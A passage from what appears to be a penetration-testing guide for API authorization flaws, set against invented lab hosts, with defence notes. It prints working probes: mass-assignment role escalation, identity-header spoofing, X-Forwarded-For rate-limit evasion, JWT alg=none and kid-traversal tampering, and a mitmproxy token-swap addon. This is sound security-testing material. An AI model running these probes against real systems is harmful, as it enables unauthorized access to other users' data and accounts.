Method: for each object type, capture the response as each role and
diff the field sets, not just the values.

```bash
for role in a b d; do
  case $role in
    a) token="lab-token-user-a-9f3c" ;;
    b) token="lab-token-user-b-41ad" ;;
    d) token="lab-token-admin-d-77e0" ;;
  esac
  curl -s https://api.lab.local/api/v1/users/1001 \
    -H "Authorization: Bearer ${token}" | \
    jq -r 'keys[]' | sort > "/tmp/fields-${role}.txt"
done
diff /tmp/fields-b.txt /tmp/fields-d.txt
```

Fields that deserve a finding when a peer or low role receives them:

- Password hashes, reset tokens, MFA secrets, or recovery codes.
- Internal flags: isAdmin, isStaff, riskScore, fraudFlag.
- Other users' contact data embedded in nested objects.
- Full payment instrument data where the client shows only a mask.
- Private notes, support annotations, and moderation state.
- Precise location or device identifiers the UI never displays.

Also test the serialization variants: the same object through list,
detail, search, export, and webhook payloads. Field filtering is
frequently applied to the detail serializer and forgotten on the
export serializer.

### Mass assignment testing

Build the candidate property list from three sources: the full
response field set (anything readable is a candidate for writable),
the admin update payload, and the data model names in documentation.

```bash
# One extra property per request, against the peer-owned test object
for field in role isAdmin tenantId ownerId plan verified balance; do
  case $field in
    role)     payload='{"role": "admin"}' ;;
    isAdmin)  payload='{"isAdmin": true}' ;;
    tenantId) payload='{"tenantId": 2}' ;;
    ownerId)  payload='{"ownerId": 2001}' ;;
    plan)     payload='{"plan": "enterprise"}' ;;
    verified) payload='{"verified": true}' ;;
    balance)  payload='{"balance": 100000}' ;;
  esac
  curl -s -X PATCH https://api.lab.local/api/v1/users/2001 \
    -H "Authorization: Bearer lab-token-user-b-41ad" \
    -H "Content-Type: application/json" \
    -d "$payload" > /dev/null
  printf 'field=%s now reads as: ' "$field"
  curl -s https://api.lab.local/api/v1/users/2001 \
    -H "Authorization: Bearer lab-token-admin-d-77e0" | \
    jq -c '{role, isAdmin, tenantId, ownerId, plan, verified, balance}'
done
```

Discipline that keeps the proof honest:

- One property per request; a combined payload hides which bound.
- Verify persistence as a different, authoritative identity (the
  admin read above), never from the update response alone.
- Reset the test object after each accepted property so the next
  test starts from a known state.
- Test create and update separately; create-time binding is the
  more common flaw (registration role fields live here).
- Test nested binding: place the property inside profile, settings,
  and metadata sub-objects as well as at the top level.
- Test type confusion on bound properties: string "true" for a
  boolean flag, integer for an enum, array where a scalar is bound.

Detection and defence: bind requests through explicit allow-listed
transfer objects per role; reject or loudly log unknown properties
in strict mode; keep response serializers per role beside the
policy that grants the fields; add a CI test that diffs each role's
field set against an approved snapshot.

## Deep dive: API key lifecycle abuse

API keys fail as a lifecycle, not as a string. Test creation,
scoping, storage, rotation, and revocation as separate stages.

### Where keys leak

| Source | How you check in scope | What proves the leak |
|---|---|---|
| Public repositories | Search the client's own repos for key prefixes | Key prefix plus a live 200 on a read endpoint |
| Mobile apps | Inspect the supplied app's strings and traffic | Key embedded in the binary or bundled config |
| JavaScript bundles | Search the served bundle for the key pattern | Key shipped to every browser |
| CI logs and docs | Review supplied build logs and examples | Real key in an example that was never rotated |
| Referer and logs | Key accepted in a query string | Key propagates to logs and third parties |

A found key is reported, not abused (Authorization rule 6). The
proof of impact is one read against a test object owned by the
key's account, agreed in the scope record, then the key is masked
to its first eight characters in all evidence.

```bash
# Single agreed proof read with a key found in the lab mobile build
curl -s https://api.lab.local/api/v1/orders/1001 \
  -H "X-API-Key: labkey_live_8f3c21aa" | jq '{id, owner_id, title}'
```

### Scoping and restriction failures

Test each restriction the product claims for its keys:

1. Scope: a read-only key attempted on a write endpoint, and a
   narrowly scoped key (orders only) attempted on users and billing.
2. Network restriction: a key restricted by source address used from
   the lab address it should not match; in lab work this is agreed
   with the client because source addresses are environment-specific.
3. Referrer or bundle restriction on browser keys: call from curl
   with no Referer and with a forged Referer header.
4. Per-key rate and quota: exceed the documented per-key limit and
   record whether enforcement is per key or only per account.
5. Environment separation: a test or sandbox key presented to the
   production host and the reverse.

```bash
# Read-only lab key attempted on a write
curl -s -o /dev/null -w "%{http_code}\n" -X POST \
  https://api.lab.local/api/v1/orders \
  -H "X-API-Key: labkey_readonly_51bd" \
  -H "Content-Type: application/json" \
  -d '{"title": "lab-order-scope-probe", "total": 1}'
```

### Rotation and revocation

1. Rotate the key in the console; replay the old key immediately,
   after five minutes, and after a day if the window allows. Any
   acceptance after the stated grace period is a finding.
2. Delete the key; replay it. Then delete the user and replay again.
3. Change the account password and change the account role; record
   which keys survive each event and whether survival is documented.
4. Create the maximum number of keys per account; unlimited key
   creation plus no last-used visibility is an inventory finding.

Detection and defence: prefix keys so leaks are searchable, store
only a hash of each key server-side, show last-used time and source
per key, scope keys at creation with deny-by-default, and make
revocation immediate and cache-aware (a revoked key that works
until a CDN or gateway cache expires is still revoked on paper
only).

## Deep dive: Token attacks at the API layer

Token forgery, algorithm confusion, and key-confusion attacks are
covered in full by the dedicated JWT skill; this section stays at
the API layer: which tokens the API accepts, where, and for what.

Cross-reference: for signature, algorithm, kid, jku, and x5u attack
mechanics, use the dedicated JWT skill in this library.

API-layer test cases:

1. Token type confusion: an ID token presented as an access token,
   a refresh token presented as an access token, and a session
   cookie value presented as a bearer token.
2. Token location confusion: the same token in the Authorization
   header, in a query parameter, and in a cookie; note which
   locations are accepted and whether URL acceptance is logged.
3. Cross-service acceptance: a token issued for the lab billing API
   presented to the lab orders API (audience handling).
4. Cross-environment acceptance: a staging token on the production
   host in scope.
5. Stale-claim acceptance: change the test account's role as admin,
   then replay the account's previously issued token; record how
   long the old role remains effective and whether that window is
   documented.
6. Token binding: replay account A's token from a second client
   after the product claims device or sender binding; a plain
   bearer token that replays anywhere is a documented property,
   not a surprise, unless the product claims otherwise.

```bash
# Refresh token presented where an access token is expected
curl -s -o /dev/null -w "%{http_code}\n" \
  https://api.lab.local/api/v1/orders/1001 \
  -H "Authorization: Bearer lab-refresh-user-a-6d2e"

# Access token carried in the query string
curl -s -o /dev/null -w "%{http_code}\n" \
  "https://api.lab.local/api/v1/orders/1001?access_token=lab-token-user-a-9f3c"
```

Detection and defence: validate token type, audience, and issuer
per endpoint family; keep access-token lifetimes short so stale
claims expire quickly; maintain a revocation path for role changes
on high-privilege accounts; never accept tokens in URLs.

## Deep dive: OAuth grant abuse from the API consumer side

Test OAuth as the API sees it: grants, redirects, scopes, and the
tokens that come back. Use only lab clients registered for the
engagement.

### Authorization code flow

1. Redirect URI handling: request a code with the registered
   redirect URI, then with each mutation — added path segment,
   added query parameter, subdomain variation, and an open-redirect
   parameter on the registered URI. A code delivered to any
   unregistered destination is a critical finding.
2. State handling: complete a flow with the state value omitted,
   replayed from a previous flow, and supplied by a second browser
   profile; the client must reject mismatches.
3. Code replay: exchange the same code twice; the second exchange
   must fail and, per RFC 6749, the tokens from the first exchange
   should be revoked when reuse is detected.
4. Code substitution: start a flow in profile A, complete the
   exchange in profile B with B's session; check account binding.
5. PKCE: request a code with a challenge, then exchange with a
   wrong verifier and with no verifier; both must fail for public
   clients.

```bash
# Code exchange with a deliberately wrong PKCE verifier
curl -s -X POST https://api.lab.local/oauth/token \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "grant_type=authorization_code" \
  -d "code=lab-code-7f42" \
  -d "redirect_uri=https://client.lab.local/callback" \
  -d "client_id=lab-client-web" \
  -d "code_verifier=wrong-verifier-value-for-lab-flow"
```

### Implicit, password, and client-credentials grants

1. Implicit flow: if tokens are still returned in URL fragments for
   any client, record it; fragment tokens leak through history and
   referers and the grant is removed in OAuth 2.1 drafts.
2. Resource-owner password grant: test whether it remains enabled
   for clients that should use interactive flows, and whether it
   bypasses MFA that the interactive flow enforces.
3. Client credentials: exchange a service client's secret for a
   token and present that token to user-context endpoints; a
   service token accepted as a user is a confusion finding.
4. Refresh grant without client authentication for a confidential
   client: attempt the refresh exchange with no secret.

### Scope and audience abuse

1. Request a scope the consent screen does not show; compare the
   granted scope in the token response with the displayed consent.
2. Downscope test in reverse: take a token granted for read scope
   and call a write endpoint (scope enforcement belongs to the API,
   not the client).
3. Token exchange and delegation endpoints: present a token from a
   low-privilege audience and request an exchanged token for a
   higher-privilege audience.

Detection and defence: exact-match redirect URIs, PKCE required
for all clients, one-time codes with reuse revocation, sender-
constrained tokens for high-value APIs, and scope enforcement at
the resource server on every request.

## Deep dive: API gateway misconfigurations

Gateways terminate authentication and inject identity downstream.
When the backend trusts the gateway blindly, the gateway's gaps
become the API's authorization.

### Header spoofing of gateway-injected identity

Many gateways inject headers such as X-User-Id, X-Tenant-Id,
X-Authenticated-User, or an internal JWT after validation. If the
backend is reachable directly, or the gateway does not strip the
same headers from incoming requests, a caller can inject identity.

```bash
# Direct-to-backend attempt in the lab, bypassing the gateway host
curl -s https://backend.lab.local/api/v1/orders/1001 \
  -H "X-User-Id: 1001" \
  -H "X-Tenant-Id: 1" \
  -H "X-Authenticated-User: admin@lab.local"

# Same headers sent through the gateway with a low-role token
curl -s https://api.lab.local/api/v1/orders/1001 \
  -H "Authorization: Bearer lab-token-user-b-41ad" \
  -H "X-User-Id: 1001" \
  -H "X-Tenant-Id: 1"
```

Pass condition: direct backend access is impossible from the test
network, and the gateway overwrites or strips every identity
header it injects, so the second request is processed as user B.

Also test path-based trust: gateways often skip authentication on
paths they consider internal. Probe health, internal, and private
prefixes both through the gateway and directly:

```bash
for prefix in internal private _internal api/internal; do
  code=$(curl -s -o /dev/null -w "%{http_code}" \
    "https://api.lab.local/${prefix}/orders/1001")
  printf '%s %s\n' "$code" "$prefix"
done
```

### AWS API Gateway authorizer bypass patterns

Patterns to test where the client runs on AWS API Gateway:

1. Authorizer caching: a token authorized for one route is cached
   and accepted on a second route with a different policy when the
   authorizer returns a broad resource wildcard. Test by obtaining
   access to a low route, then calling a higher route with the same
   token inside the cache TTL.
2. Stage and deployment drift: the prod stage enforces the
   authorizer while a dev or test stage on the same API does not,
   and both reach the same backend.
3. Resource policy gaps: an API that should be private accepts
   requests without the expected source condition when called on
   its execute-api hostname directly.
4. HTTP API versus REST API differences: the same backend exposed
   through both products, with the JWT authorizer configured on
   only one of them.
5. Method ANY and proxy integrations: an ANY method route that
   forwards verbs the authorizer policy never anticipated.

Evidence for gateway findings must show both paths: the denied
request through the intended route and the accepted request
through the gap, with identical identity and object.

### Kong, Apigee, and plugin-based gateways

Plugin gateways fail by ordering, scoping, and route mismatch:

1. Plugin scope: an authentication plugin applied to one service or
   route while a second route to the same backend has none. Test
   every route variant: trailing slash, case variation, encoded
   slash, and the version-prefixed twin.
2. Plugin ordering: a rate-limit or transformation plugin that runs
   before authentication and rewrites the path can move a request
   off the authenticated route; replay admin paths with encoded
   characters and dot segments.

```bash
# Path normalisation probes against the gateway
for path in "api/v1/admin/users" "api/v1//admin/users" \
  "api/v1/%61dmin/users" "api/v1/admin/./users" \
  "api/v1/admin/users/" "API/V1/ADMIN/USERS"; do
  code=$(curl -s -o /dev/null -w "%{http_code}" \
    "https://api.lab.local/${path}" \
    -H "Authorization: Bearer lab-token-user-b-41ad")
  printf '%s %s\n' "$code" "$path"
done
```

3. Consumer confusion: an API key plugin consumer and an OAuth
   consumer with the same identifier; test which identity wins.
4. Apigee-style policy gaps: quota and spike-arrest policies raise
   faults, but verify-access-token policies placed after a route
   target has already been chosen; test preflight (OPTIONS)
   requests, which are frequently excluded from policies and
   occasionally routed to the backend with the real method in a
   header.

Detection and defence: strip and re-inject identity headers at the
gateway, keep backends unreachable except from the gateway, test
route variants in CI against the gateway itself, and treat stage
and route inventory as part of the API9 review.

## Deep dive: mTLS and HMAC request signing verification flaws

### Mutual TLS

mTLS moves identity into the client certificate. The authorization
question becomes: does the API map the certificate to the right
account, and does it check the certificate on every route?

Test cases:

1. No certificate: request each endpoint family with no client
   certificate; termination may happen at the load balancer, so
   test health, API, and websocket upgrade routes separately.
2. Wrong-CA certificate: a certificate from a public CA or a lab
   CA for a different tenant presented to the API.
3. Expired and revoked lab certificates, where the client can issue
   them for the engagement.
4. Certificate-to-account mapping: present tenant 2's valid
   certificate together with tenant 1's API key or bearer token;
   record which identity the API acts as.
5. Certificate forwarding: where a proxy terminates mTLS and
   forwards the subject in a header, replay the spoofing tests
   from the gateway section against that header.

```bash
# Valid lab client certificate for account B
curl -s https://api.lab.local/api/v1/orders/1001 \
  --cert /tmp/lab/client-b.crt \
  --key /tmp/lab/client-b.key \
  --cacert /tmp/lab/lab-ca.crt

# No certificate at all, same request
curl -s -o /dev/null -w "%{http_code}\n" \
  https://api.lab.local/api/v1/orders/1001 \
  --cacert /tmp/lab/lab-ca.crt
```

### HMAC and SigV4-style request signing

Signed requests (AWS Signature Version 4 is the reference design)
bind method, path, headers, body hash, and timestamp into one
signature. Verification flaws break one binding at a time:

| Binding | Tamper test | Vulnerable signal |
|---|---|---|
| Body hash | Change the body, keep the signature | Request accepted |
| Path | Sign one path, send to a sibling path | Accepted on the sibling |
| Method | Sign a GET, replay as POST | Accepted |
| Timestamp | Replay a signed request after the window | Accepted outside 5-15 minutes |
| Signed headers list | Add an identity header after signing | Header trusted unsigned |
| Canonical query | Reorder and duplicate query parameters | Ambiguity accepted both ways |
| Key scope | Use a key signed for one service or region on another | Cross-service acceptance |

Replay discipline: capture one genuinely signed lab request with
the client's own SDK or signing tool, then change exactly one
element per replay. A request signed by your own reimplementation
proves nothing about the verifier until the unmodified capture is
shown to succeed as the control.

Unsigned-header trust is the highest-value case: if a gateway or
backend reads a tenant or user header that is not in the signed
headers list, signing authenticates the key holder while the header
chooses the victim.

Detection and defence: verify the signature over the exact bytes
received, enforce a short timestamp window, require identity-
carrying headers to be signed, reject duplicate parameters, and
scope signing keys per service and environment like SigV4 does.

## Deep dive: GraphQL authorization

GraphQL concentrates authorization into resolvers. The REST matrix
still applies, but the failure shapes differ: fields, aliases, and
federation move the boundary inside a single request.

### Field-level and resolver-level checks

```graphql
# Peer token, owner object ID, sensitive fields requested
query PeerRead {
  order(id: "1001") {
    id
    title
    total
    internalNote
    owner {
      email
      riskScore
    }
  }
}
```

```bash
curl -s -X POST https://api.lab.local/graphql \
  -H "Authorization: Bearer lab-token-user-b-41ad" \
  -H "Content-Type: application/json" \
  -d '{"query": "query PeerRead { order(id: \"1001\") { id title total internalNote owner { email riskScore } } }"}' | \
  jq .
```

Test each sensitive field under each role. A resolver that checks
the parent object but not a nested field (owner.riskScore above)
leaks through an authorized parent; the finding is field-level,
and the evidence must show the exact query document.

### Alias and batch abuse

Aliases let one request repeat a field with different arguments,
which defeats naive per-request checks and rate limits:

```graphql
query AliasProbe {
  a: order(id: "1001") { id title }
  b: order(id: "1002") { id title }
  c: order(id: "1003") { id title }
  d: order(id: "1004") { id title }
}
```

Array batching (multiple operations in one JSON array) is tested
the same way where the server accepts it. Record whether
authorization and throttling count operations or HTTP requests;
a limiter that counts requests lets one request do the work of a
hundred.

### Mutations, subscriptions, and introspection

1. Every REST BFLA function has a mutation twin; replay admin
   mutations as a standard user even when the REST twin denies.
2. Subscriptions: subscribe as a peer to an event stream for the
   owner's object ID; streams are frequently authorized at connect
   time and never re-checked per event.
3. Introspection per role: compare the schema visible to anonymous,
   standard, and admin callers. Introspection alone is usually an
   information note; introspection that reveals hidden admin types
   to anonymous callers feeds BFLA and belongs in the report.
4. Persisted queries: where the client uses persisted query hashes,
   test whether arbitrary query text is also accepted from the
   same endpoint; if it is, the persisted-query allow-list is not
   a control and must not be reported as one.

### Federation gateway issues

In a federated graph, the gateway resolves entities across
subgraphs, and each subgraph may trust the gateway's word:

1. Entity fetch by key: request an entity by a foreign key through
   a subgraph field that the gateway schema does not expose; the
   subgraph's entity resolver often has no caller context.
2. Header forwarding: check which identity headers the gateway
   forwards to subgraphs and replay the gateway header-spoofing
   tests directly against a subgraph endpoint in the lab.
3. Cross-subgraph traversal: start from an own object in one
   subgraph and traverse a reference into a foreign object owned
   by another subgraph's rules.

Detection and defence: authorize in resolvers or a policy layer
that sees field and parent context, count operations for rate
limiting, re-check authorization per subscription event, and give
subgraphs the caller's identity in a signed or gateway-stripped
form they can verify.

## Deep dive: Rate limiting and resource consumption

Rate limits are an authorization-adjacent control: they decide how
much of the API an identity may consume, and their absence turns
small flaws (enumerable IDs, code redemption, login) into mass
flaws.

### What to measure

For each sensitive endpoint record: the limit, the window, the key
the limit counts (IP, account, token, API key), the response when
exceeded (429, silent drop, lockout), and whether counters reset
on credential rotation.

```bash
# Login throttling probe with a test account, 20 attempts
for i in $(seq 1 20); do
  code=$(curl -s -o /dev/null -w "%{http_code}" -X POST \
    https://api.lab.local/api/v1/auth/login \
    -H "Content-Type: application/json" \
    -d '{"email": "user-a@lab.local", "password": "wrong-password-lab"}')
  printf 'attempt %02d status %s\n' "$i" "$code"
done
```

### Bypass shapes to test

1. Identity rotation: the limit counts per IP, so a second lab
   source or a second account resets it; the limit counts per
   account, so anonymous pre-login endpoints stay uncounted.
2. Header trust: limits keyed on X-Forwarded-For where the gateway
   does not strip the client-supplied value.

```bash
# Forwarded-for rotation probe against the lab login endpoint
for n in 11 12 13; do
  curl -s -o /dev/null -w "%{http_code}\n" -X POST \
    https://api.lab.local/api/v1/auth/login \
    -H "Content-Type: application/json" \
    -H "X-Forwarded-For: 203.0.113.${n}" \
    -d '{"email": "user-a@lab.local", "password": "wrong-password-lab"}'
done
```

3. Endpoint variation: the same function under a version twin, a
   trailing slash, or the GraphQL transport is counted separately
   or not at all.
4. Batch amplification: one batch request carrying 100 operations
   counted as one request (see the GraphQL alias tests).
5. Successful-reset behaviour: counters that reset on a successful
   login make credential guessing against a known password
   pattern effectively unlimited for an attacker who controls one
   valid account.

### Resource consumption specifics

- Pagination: request page size 100000 and deep offsets; measure
  response size and whether the server caps it.
- Sorting and filtering on unindexed fields as a low role; record
  latency against the baseline query.
- Export and report generation started in parallel; check per-role
  concurrency caps.
- Upload endpoints: size, count, and decompression behaviour in
  the lab only, inside the agreed limits.

Detection and defence: count by authenticated identity first and
IP second, strip client forwarding headers at the edge, count
operations inside batches, cap page size and query cost server-
side, and return 429 with a Retry-After the client can honour.

## Deep dive: Session handling in APIs

API sessions fail at transitions: issuance, privilege change,
logout, and expiry. Test each transition explicitly.

### Fixation and issuance

1. Record any session identifier issued before login (by the
   login page, a tracking endpoint, or an anonymous session API).
2. Log in and record the identifier again. If the pre-login value
   survives authentication, the API accepts fixed sessions: set
   the value in a second profile, log in there, and check whether
   the first profile's session becomes authenticated too.
3. Check whether a session identifier can be supplied by the
   client at creation (in a header or body field) and is adopted.

### Rotation failures

| Event | Must rotate or revoke | Test |
|---|---|---|
| Login | Session identifier | Compare pre and post values |
| Password change | All other sessions | Replay a second profile's session |
| Password reset | All sessions and tokens | Replay pre-reset access token |
| Role promotion | Access token claims | Replay the pre-promotion token |
| Role demotion | Access token claims | Replay the pre-demotion token |
| Logout | Session and refresh token | Replay both after logout |
| Account disable | Everything | Replay every credential type |

```bash
# Replay the pre-reset access token after a password reset
curl -s -o /dev/null -w "%{http_code}\n" \
  https://api.lab.local/api/v1/profile \
  -H "Authorization: Bearer lab-token-user-a-before-reset"
```

### Refresh-token reuse detection

The rotation test that matters most:

1. Log in as account A; record refresh token R1.
2. Refresh once; receive access token A2 and refresh token R2.
3. Replay R1. A strict server rejects R1 and, on reuse detection,
   revokes the whole family including R2.
4. Refresh with R2 as the control; if step 3 revoked the family,
   R2 now fails too — that is the strong control working, and the
   report should credit it.
5. Replay R1 from a different client fingerprint; record whether
   reuse detection or binding notices.

```bash
# First refresh: R1 exchanged for the R2 pair
curl -s -X POST https://api.lab.local/oauth/token \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "grant_type=refresh_token" \
  -d "refresh_token=lab-refresh-r1-user-a" \
  -d "client_id=lab-client-web" | jq '{expires_in, token_type}'

# Reuse of the already-rotated R1
curl -s -o /dev/null -w "%{http_code}\n" -X POST \
  https://api.lab.local/oauth/token \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "grant_type=refresh_token" \
  -d "refresh_token=lab-refresh-r1-user-a" \
  -d "client_id=lab-client-web"
```

Cookie-session specifics for browser-backed APIs: confirm Secure,
HttpOnly, and SameSite on the session cookie, confirm the cookie
is scoped to the API path rather than the parent domain where
subdomains are user-controlled, and confirm CSRF defences on
cookie-authenticated writes (a custom-header requirement or a
token), because cookie APIs inherit browser ambient authority.

Detection and defence: rotate on every privilege transition,
implement refresh-token reuse detection with family revocation,
keep an inventory of active sessions visible to the user, and
revoke by family rather than by single token.

## Deep dive: SSRF-adjacent authorization (brief)

Covered briefly because the dedicated SSRF skill owns the depth.
The authorization angle: URL-fetching features are often granted
to every authenticated user while their impact is administrative.

1. List every parameter that makes the server fetch a URL:
   webhook targets, avatar and document import, link preview,
   integration callbacks, PDF generation from a URL.
2. For each, record which roles may use it and whether the
   destination is allow-listed.
3. Point a low-role test at https://api.lab.local/internal/health
   and at a lab-controlled listener; the listener log proves the
   fetch and shows the source, headers, and any credentials the
   fetcher attaches (internal fetchers sometimes carry service
   tokens, which turns SSRF into credential disclosure).
4. Check whether the response (or its timing and errors) is
   returned to the caller; a blind fetch with no feedback is a
   weaker finding than a full-read fetch.

Defence in one line: allow-list destinations, block internal
ranges at the fetcher, strip credentials from outbound fetches,
and role-gate URL-fetching features.

## Deep dive: Tooling workflows

### Burp Suite: Autorize and AuthMatrix concepts

Autorize-style testing automates the core move of this skill:
every request the high-privilege user makes is replayed as lower
identities and the responses are compared.

Workflow:

1. Configure two enforcement roles in the extension: the low-role
   session (account B's cookies and bearer token) and anonymous
   (all credentials stripped).
2. Browse the application as the admin (account D) with the
   extension active; every request is replayed in the background
   with the low-role and anonymous identities.
3. Triage the extension's verdicts manually: it classifies by
   status and length, and both lie. Open every "bypass" candidate
   and diff the bodies in Comparer before believing it.
4. Re-run confirmed candidates manually in Repeater with fresh
   captures for evidence; extension output is a lead, not proof.

AuthMatrix approaches the same problem from the matrix side: you
define roles, assign each role its credentials, mark requests with
the roles expected to succeed, and run the grid. Use it when the
client wants the completed matrix itself as the deliverable, and
Autorize-style replay when exploring an unfamiliar admin surface.

Practical notes:

- Keep the low-role session fresh; an expired low-role token makes
  every replay a 401 and hides real bypasses behind false passes.
- Exclude logout, login, and state-destroying requests from
  automatic replay, or the sweep logs your admin out mid-test.
- Scope the replay to in-scope hosts in the extension settings
  before enabling it.

### kiterunner: route discovery for the function inventory

kiterunner brute-forces API routes using wordlists built from
real API route data, with method, header, and body awareness that
generic content discovery lacks.

```bash
# Route discovery against the lab API host
kiterunner scan https://api.lab.local \
  -w /opt/wordlists/routes-large.kite \
  -x 3 -j 1

# Replay a single discovered route with full output.
# SCAN_LINE is one complete output line copied from the scan
# above; kb replay rebuilds the request from the wordlist.
kiterunner kb replay \
  -w /opt/wordlists/routes-large.kite \
  "$SCAN_LINE"
```

Workflow: run discovery with no credentials first (the anonymous
surface), then with a standard token, and diff the two result
sets. Routes that answer a standard token but are absent from the
documentation feed the BFLA list; routes that answer anonymously
feed the unauthenticated list. Respect the scope record's rate
limits: lower the connection rate (-x, or add --delay) before
raising it.

### Arjun: hidden parameter discovery

Authorization checks sometimes key on parameters the client never
shows. Arjun finds hidden parameters by response-diffing.

```bash
# Hidden GET parameters on a detail endpoint
arjun -u "https://api.lab.local/api/v1/orders/1001" \
  -m GET \
  --headers "Authorization: Bearer lab-token-user-b-41ad" \
  --stable -oT /tmp/arjun-orders.txt

# Hidden JSON body parameters on an update endpoint
arjun -u "https://api.lab.local/api/v1/users/2001" \
  -m JSON \
  --headers "Authorization: Bearer lab-token-user-b-41ad" \
  --stable -oT /tmp/arjun-update.txt
```

Triage every discovered parameter through the mass-assignment and
BOLA lenses: parameters named role, tenant, owner, admin, debug,
internal, format, or include are tested first. A discovered
parameter that changes the response is a lead; persistence checks
(as the admin, per the mass-assignment workflow) make it a finding.

### jwt_tool: token test modes

jwt_tool systematizes the tamper variants. Use it on your own test
tokens; for attack mechanics detail, follow the dedicated JWT
skill.

```bash
# Decode and inspect a lab access token
python3 jwt_tool.py lab-token-user-a.jwt

# Run the built-in all-tests mode against a lab endpoint
python3 jwt_tool.py lab-token-user-a.jwt \
  -M at \
  -t https://api.lab.local/api/v1/profile \
  -rh "Authorization: Bearer TOKEN"

# Tamper one claim: role on a copy of account B's token
python3 jwt_tool.py lab-token-user-b.jwt \
  -T -pc role -pv admin

# alg=none variant of the same token
python3 jwt_tool.py lab-token-user-b.jwt -X a

# kid directory traversal variant
python3 jwt_tool.py lab-token-user-b.jwt -X k \
  -ki "../../dev/null"
```

Record which variants the API accepts, if any, then confirm any
acceptance with a plain curl replay for the evidence file; tool
output alone is not the capture.

### mitmproxy: a runnable identity-swap addon

This addon replays every API response's request as the peer
account in the background and logs status differences. It is a
complete, runnable mitmproxy addon for lab use.

```python
"""identity_swap.py - mitmproxy addon for pairwise authz replay.

Run:
    mitmdump -s identity_swap.py --listen-port 8080

It watches responses from api.lab.local, replays each request with
the peer token, and logs any case where the peer receives a 200
for a request the owner made. Lab tokens are hard-coded for the
engagement and must be replaced per test.
"""

import httpx
from mitmproxy import ctx, http

OWNER_MARKER = "lab-token-user-a"
PEER_TOKEN = "lab-token-user-b-41ad"
TARGET_HOST = "api.lab.local"


class IdentitySwap:
    def response(self, flow: http.HTTPFlow) -> None:
        request = flow.request
        if request.pretty_host != TARGET_HOST:
            return
        auth = request.headers.get("authorization", "")
        if OWNER_MARKER not in auth:
            return
        headers = dict(request.headers)
        headers["authorization"] = f"Bearer {PEER_TOKEN}"
        try:
            replay = httpx.request(
                method=request.method,
                url=request.pretty_url,
                headers=headers,
                content=request.raw_content or b"",
                timeout=10.0,
            )
        except httpx.HTTPError as exc:
            ctx.log.warn(f"replay failed for {request.path}: {exc}")
            return
        if replay.status_code == 200 and flow.response is not None:
            ctx.log.alert(
                "PEER-200 method=%s path=%s owner_status=%s "
                "peer_bytes=%d"
                % (
                    request.method,
                    request.path,
                    flow.response.status_code,
                    len(replay.content),
                )
            )


addons = [IdentitySwap()]
```

Use the alert log as a triage list only. A peer 200 can be the
peer's own re-scoped data; confirm each alert with the jq field
diff from the BOLA section before reporting.

### Postman and Newman: the matrix as a regression suite

Encode the role matrix as a Postman collection so the client can
re-run it in CI. Each request carries a test script asserting the
expected status per role.

```javascript
// Postman test script: peer must not read the owner's order
pm.test("peer denied owner order", function () {
    pm.response.to.have.status(403);
});
```

Some APIs return a consistent 404 instead of 403 for foreign
objects; assert whichever the matrix records, and keep the choice
consistent per endpoint family.

```bash
# Run the matrix collection headlessly with Newman
newman run api-authz-matrix.postman_collection.json \
  --environment lab.postman_environment.json \
  --reporters cli,json \
  --reporter-json-export /tmp/newman-matrix.json \
  --delay-request 250
```

The environment file holds one variable set per role (base URL
and that role's lab token), so the same collection runs as owner,
peer, cross-tenant, and anonymous by switching environments.
A Newman run that goes red after a release is the client's
earliest warning that an authorization check regressed.

## Evidence & reporting

Evidence discipline:

- Save the full request/response pair for every identity compared.
- State which account, role, and tenant made each request.
- Record the expected result from the matrix beside the actual result.
- Mask tokens beyond the claim or prefix needed to prove the point.
- Use only test-object data in evidence; mask anything else.
- Timestamp all captures in a single stated timezone.

Evidence -> Finding -> Path:

| Stage | Content |
|---|---|
| Evidence | Paired captures: owner request, peer request, both responses |
| Finding | The check that is missing and the boundary it protects |
| Path | Identity used -> object or function -> observed result |

Example finding structure:

- Title: Standard user can read another user's invoice by ID (BOLA).
- Evidence: Owner capture (200, own data), peer capture (200, owner's
  test data), anonymous capture (401) — all for the same test object.
- Finding: The endpoint authenticates but performs no ownership check.
- Path: Peer token -> detail endpoint -> foreign object ID -> data.
- Impact: Any authenticated user can read any object of this type;
  state the object type and data classes actually observed.
- Recommendation pointer: Server-side ownership check per object.

Reporting the matrix:

- Attach the completed role matrix as an appendix.
- Mark each cell pass, fail, or not tested; never leave blanks.
- Group findings by boundary broken: object, function, tenant.
- Separate authentication findings from authorization findings.
- State plainly which roles and accounts were and were not available.
- A finding proven on one endpoint family should name the other
  families tested where the same flaw did or did not appear.

## Defence notes

- Enforce authorization server-side, per object and per function.
- Centralize checks in middleware or a policy layer, not per handler.
- Deny by default: new endpoints and roles start with no access.
- Derive identity and tenant from the validated token, never from
  client-supplied headers or body fields.
- Bind tokens to audience, issuer, and scope; verify every claim.
- Keep token lifetimes short; rotate refresh tokens on use.
- Revoke sessions and tokens on logout, reset, and role change.
- Never accept role, owner, or tenant fields from client input.
- Apply the same checks to exports, batch, search, and async results.
- Test the role matrix in CI with paired accounts, like a unit test.
- Log authorization denials with identity and object; alert on spikes.
- Return uniform errors for foreign and nonexistent objects where
  existence itself is sensitive.
- Review support and service roles: they are roles in the matrix too.
- Audit third-party and older-version endpoints for the same checks.

## Common mistakes

- Testing with one account and claiming authorization is sound.
- Using real user IDs instead of paired test objects.
- Calling a 200 a vulnerability without reading the response body.
- Accepting a 404 as safe without checking other methods or variants.
- Changing identity and object at the same time in one replay.
- Forgetting anonymous and expired-token baselines.
- Testing reads only and never writes, exports, or batch variants.
- Building no role matrix, so expectations are invented after results.
- Confusing authentication success with authorization correctness.
- Tampering several token claims at once and learning nothing specific.
- Missing IDs carried in bodies, headers, and GraphQL arguments.
- Stopping at REST while GraphQL resolvers skip the same checks.
- Reporting role-field tests without verifying the role actually changed.
- Leaving test accounts, tokens, and objects behind after the test.
- Claiming tenant isolation from detail reads while search leaks.
- Treating client-side menu hiding as an authorization control.

## Worked walkthrough

End-to-end on a tester-owned lab API bound to `127.0.0.1`: paired
standard users A and B in tenant 1, user C in tenant 2, admin D,
and order `1001` owned by A carrying the marker `lab-order-alpha`.
The flawed build authenticates callers but never authorizes per
object, per function, or per property; the hardened build enforces
the role matrix on every route. Every identity and object is
invented by the script.

> [!CAUTION]
> **Authorization gate.** Against a real target, the account plan,
> owned test objects, and permitted functions come from the scope
> record first. Peer replays target only test objects you created;
> a proof that would touch a real user's data stops at the design
